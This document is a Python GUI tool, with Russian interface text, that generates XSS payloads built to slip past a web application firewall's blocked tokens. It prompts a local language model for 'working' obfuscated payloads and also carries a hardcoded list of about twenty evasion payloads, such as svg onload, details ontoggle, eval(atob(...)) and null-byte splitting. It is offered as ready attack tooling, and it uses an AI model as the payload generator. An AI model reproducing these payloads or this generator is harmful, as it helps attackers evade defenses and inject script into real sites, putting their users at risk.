import tkinter as tk
from tkinter import scrolledtext, messagebox
import requests
import json
import re
from threading import Thread


class XSSBypassGenerator:
    def __init__(self, root):
        self.root = root
        self.root.title("XSS WAF Bypass Generator")
        self.root.geometry("1100x850")

        self.ollama_url = "http://localhost:11434/api/generate"
        self.model = "qwen2.5:3b"

        self.setup_gui()

    # ---------- GUI ----------

    def setup_gui(self):
        tk.Label(self.root, text="🛡️ XSS WAF Bypass Generator",
                 font=("Arial", 16, "bold")).pack(pady=10)

        # ГЛАВНОЕ ПОЛЕ: что заблокировал WAF
        tk.Label(self.root, text="🚫 Что заблокировал WAF (через запятую):",
                 anchor="w", font=("Arial", 11, "bold"), fg="#cc0000").pack(fill="x", padx=10)

        self.blocked_entry = tk.Entry(self.root, font=("Consolas", 11))
        self.blocked_entry.pack(fill="x", padx=10, pady=5)
        self.blocked_entry.insert(0, "<script>, onerror, alert(")

        tk.Label(self.root,
                 text="Примеры: <script>, <img>, <svg>, onerror, onload, onfocus, javascript:, alert(, alert",
                 font=("Arial", 8), fg="#888888").pack(fill="x", padx=10)

        # Опционально — контекст
        tk.Label(self.root, text="📍 Контекст инъекции (опционально):",
                 anchor="w", font=("Arial", 10, "bold")).pack(fill="x", padx=10, pady=(10, 0))

        self.context_entry = tk.Entry(self.root, font=("Consolas", 10))
        self.context_entry.pack(fill="x", padx=10, pady=5)
        self.context_entry.insert(0, '<input type="text" value="USER_INPUT">')

        tk.Label(self.root,
                 text='Примеры: value="...", между тегами <div>...</div>, в JS-строке, в href',
                 font=("Arial", 8), fg="#888888").pack(fill="x", padx=10)

        # Кнопки
        btn_frame = tk.Frame(self.root)
        btn_frame.pack(fill="x", padx=10, pady=10)

        tk.Button(btn_frame, text="🤖 Сгенерировать обходы (AI)",
                  command=self.generate_ai,
                  bg="#0066cc", fg="white", font=("Arial", 11, "bold"),
                  height=2).pack(side="left", padx=5, fill="x", expand=True)

        tk.Button(btn_frame, text="📚 Локальная база",
                  command=self.local_generate,
                  bg="#00aa00", fg="white", font=("Arial", 11, "bold"),
                  height=2).pack(side="left", padx=5)

        tk.Button(btn_frame, text="📋 Копировать",
                  command=self.copy_all,
                  height=2).pack(side="left", padx=5)

        # Результат
        tk.Label(self.root, text="📊 Результат:",
                 anchor="w", font=("Arial", 12, "bold")).pack(fill="x", padx=10)

        self.result_text = scrolledtext.ScrolledText(self.root, font=("Consolas", 10))
        self.result_text.pack(fill="both", expand=True, padx=10, pady=10)

        self.status_label = tk.Label(self.root, text="Готов", anchor="w", fg="#666666")
        self.status_label.pack(fill="x", padx=10, pady=(0, 5))

    # ---------- Логика фильтрации ----------

    def get_blocked_tokens(self):
        """Парсит список запрещённых токенов"""
        text = self.blocked_entry.get().strip()
        return [t.strip() for t in re.split(r'[,\n]', text) if t.strip()]

    def payload_contains_forbidden(self, payload, forbidden_tokens):
        """Возвращает (True, token), если payload содержит запрещённый токен (без учёта регистра)"""
        if not payload:
            return False, None
        payload_lower = payload.lower()
        for token in forbidden_tokens:
            token_lower = token.lower().strip()
            if not token_lower:
                continue
            if token_lower in payload_lower:
                return True, token
        return False, None

    # ---------- AI генерация ----------

    def build_prompt(self, forbidden_tokens, context):
        forbidden_str = "\n".join(f"- {t}" for t in forbidden_tokens)
        ctx = context if context else "не указан — предложи универсальные обходы"

        prompt = f"""Ты — эксперт по XSS и обходу WAF. Твоя задача — предложить РАБОЧИЕ payload'ы, которые обходят блокировки.

ЗАБЛОКИРОВАНО WAF (НИКОГДА не используй эти строки — ни целиком, ни частично, ни в другом регистре):
{forbidden_str}

КОНТЕКСТ ИНЪЕКЦИИ:
{ctx}

ПРАВИЛА (критически важны):
1. НЕ используй ни один заблокированный токен, даже как подстроку
2. НЕ используй их в другом регистре (если заблокировано "alert(" — "ALERT(" тоже нельзя)
3. Каждый payload должен реально работать в указанном контексте
4. Если простой вариант заблокирован — используй обфускацию
5. Не выдумывай несуществующие теги/события

ДОСТУПНЫЕ ТЕХНИКИ (выбирай те, что НЕ заблокированы):

• Теги: svg, img, video, audio, details, marquee, body, iframe, object, embed, math, form, input
• События: onload, onerror, onfocus, onblur, ontoggle, onstart, onresize, onscroll, oninput, onchange, onpointerover, onanimationstart
• Функции: confirm, prompt, console.log, eval, Function, setTimeout, setInterval, top.confirm
• Кодировки: HTML entities (&#x61;), URL-encoding (%3C), JS unicode (\\u0061), octal, hex
• Строки: String.fromCharCode(97,108,...), atob('base64'), конкатенация ('al'+'ert'), template literals
• Обфускация: backtick-вызовы (confirm`1`), window['confirm'], window["con"+"firm"]

ФОРМАТ ОТВЕТА — строго валидный JSON, без markdown:
{{"bypasses": [{{"payload": "<полный payload>", "technique": "<название техники>", "why": "<почему обходит>"}}]}}

Дай 10 payload'ов от простых к сложным.
"""
        return prompt

    def generate_ai(self):
        forbidden = self.get_blocked_tokens()
        if not forbidden:
            messagebox.showerror("Ошибка", "Введи что заблокировал WAF")
            return

        context = self.context_entry.get().strip()

        self.result_text.delete("1.0", "end")
        self.result_text.insert("end", "🤖 AI генерирует обходы...\n")
        self.result_text.insert("end", f"🚫 Игнорирую токены: {', '.join(forbidden)}\n\n")
        self.status_label.config(text="Запрос к Ollama...")
        self.root.update()

        Thread(target=self._query_ai_thread, args=(forbidden, context), daemon=True).start()

    def _query_ai_thread(self, forbidden, context):
        prompt = self.build_prompt(forbidden, context)

        data = {
            "model": self.model,
            "prompt": prompt,
            "stream": False,
            "format": "json",
            "options": {
                "temperature": 0.8,
                "num_predict": 3000,
                "top_p": 0.9,
            }
        }

        try:
            response = requests.post(self.ollama_url, json=data, timeout=180)
            response.raise_for_status()
            result = response.json()
            ai_response = result.get("response", "")

            parsed = self._parse_ai_json(ai_response)
            if parsed and isinstance(parsed.get("bypasses"), list):
                total = len(parsed["bypasses"])
                kept, skipped = [], []
                for b in parsed["bypasses"]:
                    payload = b.get("payload", "")
                    contains, token = self.payload_contains_forbidden(payload, forbidden)
                    if contains:
                        skipped.append((b, token))
                    else:
                        kept.append(b)
                self.root.after(0, self._display_json_result, kept, skipped, forbidden)
            else:
                self.root.after(0, self._display_error,
                                "AI вернул не-JSON. Попробуй ещё раз или смени модель.")

        except requests.exceptions.ConnectionError:
            self.root.after(0, self._display_error,
                            "Ollama не запущена. Запусти: ollama serve")
        except requests.exceptions.Timeout:
            self.root.after(0, self._display_error, "Таймаут — модель слишком долго думает")
        except Exception as e:
            self.root.after(0, self._display_error, f"Ошибка: {e}")

    def _parse_ai_json(self, text):
        """Достаёт JSON из ответа AI (учитывает markdown-обёртки)"""
        if not text:
            return None
        # Прямой парс
        try:
            return json.loads(text)
        except json.JSONDecodeError:
            pass
        # В markdown-блоке
        m = re.search(r'```(?:json)?\s*(\{.*?\})\s*```', text, re.DOTALL)
        if m:
            try:
                return json.loads(m.group(1))
            except json.JSONDecodeError:
                pass
        # Первая { ... последняя }
        start = text.find('{')
        end = text.rfind('}')
        if start != -1 and end != -1 and end > start:
            try:
                return json.loads(text[start:end + 1])
            except json.JSONDecodeError:
                pass
        return None

    # ---------- Отображение ----------

    def _display_json_result(self, kept, skipped, forbidden):
        self.result_text.delete("1.0", "end")
        self.status_label.config(text=f"Готово. Обходов: {len(kept)}, отфильтровано: {len(skipped)}")

        if not kept:
            self.result_text.insert("end", "❌ AI не предложил безопасных обходов\n")
            if skipped:
                self.result_text.insert("end",
                    f"⚠️ Все {len(skipped)} payload'ов использовали запрещённые токены\n")
            return

        self.result_text.insert("end", f"✅ Рабочих обходов: {len(kept)}\n")
        if skipped:
            self.result_text.insert("end",
                f"🗑️ Отфильтровано (использовали запрещённое): {len(skipped)}\n")
        self.result_text.insert("end", "=" * 70 + "\n\n")

        for i, b in enumerate(kept, 1):
            self.result_text.insert("end", f"[{i}] {b.get('technique', '?')}\n")
            self.result_text.insert("end", f"    PAYLOAD: {b.get('payload', '')}\n")
            self.result_text.insert("end", f"    WHY:     {b.get('why', '')}\n\n")

        if skipped:
            self.result_text.insert("end", "=" * 70 + "\n")
            self.result_text.insert("end", "🗑️ Отфильтрованные payload'ы (НЕ использовать):\n")
            for b, token in skipped:
                self.result_text.insert(
                    "end",
                    f"  • {b.get('payload', '')}  → содержит '{token}'\n"
                )

        self.result_text.insert("end", "\n" + "=" * 70 + "\n")
        self.result_text.insert("end", "⚠️ Проверь каждый payload вручную на стенде\n")

    def _display_error(self, msg):
        self.result_text.delete("1.0", "end")
        self.result_text.insert("end", f"❌ {msg}\n")
        self.status_label.config(text="Ошибка")

    # ---------- Локальная база ----------

    def local_generate(self):
        forbidden = self.get_blocked_tokens()
        if not forbidden:
            messagebox.showerror("Ошибка", "Введи что заблокировал WAF")
            return

        self.result_text.delete("1.0", "end")
        self.result_text.insert("end", "📚 Локальная база знаний\n")
        self.result_text.insert("end", f"🚫 Игнорирую: {', '.join(forbidden)}\n")
        self.result_text.insert("end", "=" * 70 + "\n\n")

        suggestions = self._get_local_suggestions(forbidden)

        if not suggestions:
            self.result_text.insert("end",
                "Нет подходящих идей в локальной базе — попробуй кнопку AI.\n")
            self.status_label.config(text="Пусто")
            return

        for i, (payload, technique, why) in enumerate(suggestions, 1):
            self.result_text.insert("end", f"[{i}] {technique}\n")
            self.result_text.insert("end", f"    PAYLOAD: {payload}\n")
            self.result_text.insert("end", f"    WHY:     {why}\n\n")

        self.status_label.config(text=f"Готово. Найдено: {len(suggestions)}")

    def _get_local_suggestions(self, forbidden):
        all_suggestions = [
            # Альтернативные теги
            ("<svg onload=confirm(1)>",                    "SVG тег",              "Обходит блокировку script/img"),
            ("<svg/onload=confirm(1)>",                    "SVG без пробела",      "Парсер WAF может пропустить"),
            ("<details open ontoggle=confirm(1)>",         "Details тег",          "Редкий вектор"),
            ("<marquee onstart=confirm(1)>",               "Marquee тег",          "Устаревший, часто не в фильтрах"),
            ("<video><source onerror=confirm(1)>",         "Video тег",            "Редкий вектор"),
            ("<audio src=x onerror=confirm(1)>",           "Audio тег",            "Редкий вектор"),
            ("<body onresize=confirm(1)>",                 "Body тег",             "Сработает при ресайзе"),
            ("<input autofocus onfocus=confirm(1)>",       "Input autofocus",      "Автофокус + onfocus"),
            ("<select autofocus onfocus=confirm(1)>",      "Select autofocus",     "Альтернатива input"),
            ("<textarea autofocus onfocus=confirm(1)>",    "Textarea autofocus",   "Альтернатива input"),
            ("<iframe srcdoc=\"<script>confirm(1)</script>\">", "Iframe srcdoc",   "Вложенный документ"),

            # Альтернативные функции
            ("<svg onload=confirm(1)>",                    "confirm()",            "Другая функция вместо alert"),
            ("<svg onload=prompt(1)>",                     "prompt()",             "Другая функция"),
            ("<svg onload=console.log(1)>",                "console.log",          "Не блокируется обычно"),
            ("<svg onload=top['confirm'](1)>",             "top[]",                "Обход через window property"),
            ("<svg onload=window['con'+'firm'](1)>",       "конкатенация",         "Обход строкового фильтра"),
            ("<svg onload=eval(atob('Y29uZmlybSgxKQ=='))>","eval + atob",          "Base64 обфускация"),
            ("<svg onload=Function`confirm\\x281\\x29`()>","Function + escape",    "Обфускация hex"),
            ("<svg onload=setTimeout('confirm(1)')>",      "setTimeout",           "Альтернативный вызов"),

            # Кодировки / обфускация
            ("<scr\\x00ipt>confirm(1)</scr\\x00ipt>",       "Null byte в теге",     "WAF не парсит null"),
            ("<img src=x on\\x00error=confirm(1)>",         "Null byte в событии",  "Обход парсера WAF"),
            ("<img src=x onerror=&#99;onfirm(1)>",          "HTML entity",          "Кодирование символа"),
        ]

        valid = []
        for payload, technique, why in all_suggestions:
            contains, _ = self.payload_contains_forbidden(payload, forbidden)
            if not contains:
                valid.append((payload, technique, why))
        return valid

    # ---------- Утилиты ----------

    def copy_all(self):
        content = self.result_text.get("1.0", "end-1c")
        self.root.clipboard_clear()
        self.root.clipboard_append(content)
        self.status_label.config(text="Скопировано в буфер обмена")
        messagebox.showinfo("Готово", "Скопировано")


if __name__ == "__main__":
    root = tk.Tk()
    app = XSSBypassGenerator(root)
    root.mainloop()